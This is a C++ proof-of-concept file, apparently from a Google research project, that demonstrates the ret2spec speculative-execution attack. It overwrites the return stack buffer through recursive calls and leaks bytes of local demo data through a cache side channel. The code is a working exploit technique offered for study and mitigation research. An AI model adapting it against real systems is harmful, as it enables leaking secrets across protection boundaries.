/*
 * Copyright 2019 Google LLC
 *
 * Licensed under both the 3-Clause BSD License and the GPLv2, found in the
 * LICENSE and LICENSE.GPL-2.0 files, respectively, in the root directory.
 *
 * SPDX-License-Identifier: BSD-3-Clause OR GPL-2.0
 */

// Causes misprediction of function returns that leads to speculative execution
// of otherwise dead code. Leaks architecturally inaccessible data from the
// process's address space.
//
// PLATFORM NOTES:
// This program should leak data on pretty much any system where it compiles.
// We only require an out-of-order CPU that predicts function returns.

/**
 * Demonstration of ret2spec that exploits the fact that return stack buffers
 * have limited size and they can be rewritten by recursive invocations of
 * another function.
 * We have two functions that we named after their constant return values. First
 * the ReturnsTrue function invokes itself kRecursionDepth times and in the
 * deepest invocation it calls ReturnsFalse function. Returns_false function
 * invokes itself kRecursionDepth times. All returns of the ReturnsFalse
 * function are predicted correctly, but returns of ReturnsTrue function are
 * mispredicted to the return address of the ReturnsFalse function, because all
 * RSB pointers were rewritten by ReturnsFalse invocations. We steer those
 * mispredictions to an unreachable code path with microarchitectural side
 * effects.
 **/

#include <array>
#include <cstring>
#include <iostream>
#include <vector>
#include <sched.h>

#include "cache_sidechannel.h"
#include "instr.h"
#include "local_content.h"
#include "ret2spec_common.h"
#include "utils.h"
#include "poc.h"

// Does nothing.
static void NopFunction() {}

// Starts the recursive execution of ReturnsFalse.
static void ReturnsFalseRecursion() {
  ReturnsFalse(kRecursionDepth);
}

int main(int argc, char **argv) {
  struct poc_options options = poc_parse(argc, argv, 4);
  unsigned n = options.attempts;
  if (n > strlen(private_data))
    n = strlen(private_data);
  struct poc_result result = poc_results(n, n);
  return_true_base_case = NopFunction;
  return_false_base_case = ReturnsFalseRecursion;
  for (unsigned i = 0; i < n; ++i) {
    current_offset = i;
    char ret = Ret2specLeakByte();
    result.values[result.attempted++] = (unsigned char)ret;
    if (ret == private_data[i])
      result.correct++;
  }
  return poc_report("ret2spec", "byte", &result);
}
